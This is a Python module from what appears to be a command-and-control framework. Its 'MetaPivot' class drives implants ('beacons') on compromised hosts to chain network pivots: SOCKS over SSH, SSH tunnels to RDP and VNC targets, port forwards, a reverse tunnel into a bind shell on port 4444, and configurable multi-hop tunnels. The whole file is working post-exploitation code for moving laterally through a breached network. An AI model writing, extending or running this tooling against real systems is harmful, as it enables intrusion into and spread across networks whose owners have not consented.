"""
Meta-Pivot — Chain multiple pivots together
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db, pivot_manager

from .socks import SOCKS5Proxy
from .portfwd import PortForward
from .reverse import ReversePivot
from .bind import BindPivot
from .ssh import SSHPivot
from .rdp import RDPPivot
from .vnc import VNCPivot


class MetaPivot:
    """
    Meta-pivot module — Chain multiple pivots
    
    Methods:
    - Chain SOCKS + SSH
    - Chain SSH + RDP
    - Chain SSH + VNC
    - Chain SOCKS + Port Forward
    - Chain Reverse + Bind
    - Multi-hop tunnels
    """
    
    @staticmethod
    def chain_socks_ssh(implant_id: str, ssh_host: str, ssh_user: str,
                        local_port: int = 1080) -> Dict[str, Optional[int]]:
        """
        Chain SOCKS proxy through SSH
        
        Args:
            implant_id: Beacon ID
            ssh_host: SSH host
            ssh_user: SSH user
            local_port: Local SOCKS port
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        
        # Dynamic SSH forward (SOCKS)
        results["ssh"] = SSHPivot.dynamic_forward(implant_id, local_port, ssh_host, ssh_user)
        time.sleep(1)
        
        # SOCKS proxy on the SSH tunnel
        results["socks"] = SOCKS5Proxy.start(implant_id, local_port + 1)
        
        return results
    
    @staticmethod
    def chain_ssh_rdp(implant_id: str, ssh_host: str, ssh_user: str,
                      rdp_target: str, local_port: int = 3389) -> Dict[str, Optional[int]]:
        """
        Chain SSH tunnel to RDP
        
        Args:
            implant_id: Beacon ID
            ssh_host: SSH host
            ssh_user: SSH user
            rdp_target: RDP target
            local_port: Local RDP port
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        
        # SSH local forward to RDP target
        results["ssh"] = SSHPivot.local_forward(implant_id, local_port, rdp_target, 3389, ssh_host, ssh_user)
        time.sleep(1)
        
        # RDP tunnel
        results["rdp"] = RDPPivot.tunnel(implant_id, "localhost", local_port)
        
        return results
    
    @staticmethod
    def chain_ssh_vnc(implant_id: str, ssh_host: str, ssh_user: str,
                      vnc_target: str, local_port: int = 5900) -> Dict[str, Optional[int]]:
        """
        Chain SSH tunnel to VNC
        
        Args:
            implant_id: Beacon ID
            ssh_host: SSH host
            ssh_user: SSH user
            vnc_target: VNC target
            local_port: Local VNC port
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        
        # SSH local forward to VNC target
        results["ssh"] = SSHPivot.local_forward(implant_id, local_port, vnc_target, 5900, ssh_host, ssh_user)
        time.sleep(1)
        
        # VNC tunnel
        results["vnc"] = VNCPivot.tunnel(implant_id, "localhost", local_port)
        
        return results
    
    @staticmethod
    def chain_socks_portfwd(implant_id: str, local_socks_port: int,
                            forward_local_port: int, forward_remote_host: str,
                            forward_remote_port: int) -> Dict[str, Optional[int]]:
        """
        Chain SOCKS proxy with port forward
        
        Args:
            implant_id: Beacon ID
            local_socks_port: Local SOCKS port
            forward_local_port: Forward local port
            forward_remote_host: Forward remote host
            forward_remote_port: Forward remote port
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        
        # SOCKS proxy
        results["socks"] = SOCKS5Proxy.start(implant_id, local_socks_port)
        time.sleep(1)
        
        # Port forward through SOCKS
        results["portfwd"] = PortForward.create(implant_id, forward_local_port, forward_remote_host, forward_remote_port)
        
        return results
    
    @staticmethod
    def chain_reverse_bind(implant_id: str, target: str, port: int,
                           bind_port: int = 4444) -> Dict[str, Optional[int]]:
        """
        Chain reverse tunnel with bind shell
        
        Args:
            implant_id: Beacon ID
            target: Target
            port: Target port
            bind_port: Bind port
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        
        # Bind shell
        results["bind"] = BindPivot.create_shell(implant_id, bind_port)
        time.sleep(1)
        
        # Reverse tunnel to bind shell
        results["reverse"] = ReversePivot.create_tcp(implant_id, "localhost", bind_port, target, port)
        
        return results
    
    @staticmethod
    def multi_hop(implant_id: str, hops: List[Dict[str, Any]]) -> Dict[str, Any]:
        """
        Create multi-hop tunnel
        
        Args:
            implant_id: Beacon ID
            hops: List of hop configurations
            
        Returns:
            Dictionary of results
        """
        results = {
            "hops": [],
            "status": "success"
        }
        
        current_port = 8080
        
        for i, hop in enumerate(hops):
            hop_type = hop.get("type")
            hop_result = {}
            
            if hop_type == "ssh":
                local_port = hop.get("local_port", current_port)
                remote_host = hop.get("remote_host", "localhost")
                remote_port = hop.get("remote_port", 22)
                ssh_host = hop.get("ssh_host")
                ssh_user = hop.get("ssh_user")
                
                hop_result["task"] = SSHPivot.local_forward(
                    implant_id, local_port, remote_host, remote_port,
                    ssh_host, ssh_user
                )
                hop_result["local_port"] = local_port
                current_port += 1
                
            elif hop_type == "socks":
                port = hop.get("port", current_port)
                hop_result["task"] = SOCKS5Proxy.start(implant_id, port)
                hop_result["port"] = port
                current_port += 1
                
            elif hop_type == "portfwd":
                local_port = hop.get("local_port", current_port)
                remote_host = hop.get("remote_host")
                remote_port = hop.get("remote_port")
                
                hop_result["task"] = PortForward.create(
                    implant_id, local_port, remote_host, remote_port
                )
                hop_result["local_port"] = local_port
                current_port += 1
                
            elif hop_type == "reverse":
                target = hop.get("target")
                port = hop.get("port")
                listener_port = hop.get("listener_port", current_port)
                
                hop_result["task"] = ReversePivot.create_tcp(
                    implant_id, target, port, "0.0.0.0", listener_port
                )
                hop_result["listener_port"] = listener_port
                current_port += 1
                
            elif hop_type == "bind":
                port = hop.get("port", current_port)
                platform = hop.get("platform", "windows")
                
                hop_result["task"] = BindPivot.create_shell(implant_id, port, platform)
                hop_result["port"] = port
                current_port += 1
            
            results["hops"].append(hop_result)
            time.sleep(1)
        
        return results
    
    @staticmethod
    def stop_all(implant_id: str) -> Dict[str, Optional[int]]:
        """
        Stop all pivots
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["socks"] = SOCKS5Proxy.stop(implant_id)
        results["portfwd"] = PortForward.stop_all(implant_id)
        results["reverse"] = ReversePivot.stop(implant_id)
        results["ssh"] = SSHPivot.stop(implant_id)
        results["rdp"] = RDPPivot.stop(implant_id)
        results["vnc"] = VNCPivot.stop(implant_id)
        return results
